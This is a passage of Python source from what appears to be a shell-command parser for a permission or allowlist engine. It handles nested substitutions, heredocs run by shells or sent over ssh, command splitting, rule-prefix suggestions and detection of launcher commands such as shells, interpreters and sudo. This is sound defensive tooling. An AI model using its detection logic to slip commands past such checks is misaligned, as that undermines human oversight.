        if budget[0] < 0:
            return parsed
        inner = parse(payload, _depth + 1, budget)
        parsed.children.append(inner)
        parsed.child_subs.append(origin)
        parsed.nested.extend([*inner.subs, *inner.nested])
        parsed.unterminated = parsed.unterminated or inner.unterminated
        # the outer text goes on after a payload ($(...), `bash -c '...'`): a quote in its last comment still counts
        parsed.comment_quote = parsed.comment_quote or inner.comment_quote or inner.tail_comment_quote
        parsed.too_deep = parsed.too_deep or inner.too_deep
    # a heredoc a shell runs is its script (`bash <<'EOF'`, `cat <<EOF | sh`): checked like `bash -c "..."`, except for
    # its quotes (a stray one in a comment of a long script is not worth a prompt). The program of another
    # interpreter is not shell: such a heredoc is only kept out of the allowlist (see engine._decide_bash).
    for k, bodies in enumerate(parsed.heredocs):
        for heredoc in bodies if parsed.code_heredoc[k] == "shell" else ():
            inner = parse(heredoc.body, _depth + 1, budget)
            parsed.children.append(inner)
            parsed.child_subs.append([k])
            parsed.nested.extend([*inner.subs, *inner.nested])
            parsed.too_deep = parsed.too_deep or inner.too_deep
            # `ssh host <<EOF` runs the body on host: each command is also checked as `ssh host '<command>'`, the
            # spelling the rules about remote hosts match
            remote = [*inner.subs, *inner.nested]
            for ssh in parsed.remote_heredoc[k]:
                for c in remote:
                    parsed.children.append(_scan(f"{ssh} {shlex.quote(c)}", budget))
                    parsed.child_subs.append([k])
    return parsed


def split_commands(command: str) -> list[str]:
    """Split a shell command into simple commands (quote-aware: ``&&``, ``||``, ``;``, ``|``, ``&``, ``|&``,
    newlines and subshell parentheses split; quoted text, substitutions and heredoc bodies stay together)."""
    return parse(command).subs


def command_prefix(sub_command: str) -> str:
    """Narrowest arity prefix string for an ``always`` rule suggestion.

    ``git commit -m x`` -> ``"git commit"``; unknown commands -> first token.
    Flags never count: they are stripped before arity lookup, except python's ``-m MODULE``
    (``python -m pytest -q`` -> ``"python -m pytest"``, not ``"python pytest"``).
    """
    try:
        tokens = shlex.split(sub_command, posix=True)
    except ValueError:
        tokens = sub_command.split()
    while tokens and "=" in tokens[0] and tokens[0].split("=", 1)[0].isidentifier():
        tokens = tokens[1:]  # a leading VAR=value is not the command, and is often a secret
    python = bool(tokens) and tokens[0].startswith("python")
    tokens = [t for t in tokens if not t.startswith("-") or t in ("-", "--") or (python and t == "-m")]
    if not tokens:
        return ""
    from .arity import prefix

    return " ".join(prefix(tokens))


def is_launcher(sub_command: str) -> bool:
    """True when the command runs code given in its arguments (shells, ssh, interpreters, xargs, find, sudo ...)."""
    tokens = _tokens(sub_command)
    if tokens and _is_launcher_name(os.path.basename(tokens[0])):
        return True
    real = _strip_wrappers(tokens)
    return bool(real) and _is_launcher_name(os.path.basename(real[0]))


#: Shell tokenising for the engine's argument checks (quote-aware, wrappers such as sudo/env stripped).
tokens = _tokens
strip_wrappers = _strip_wrappers
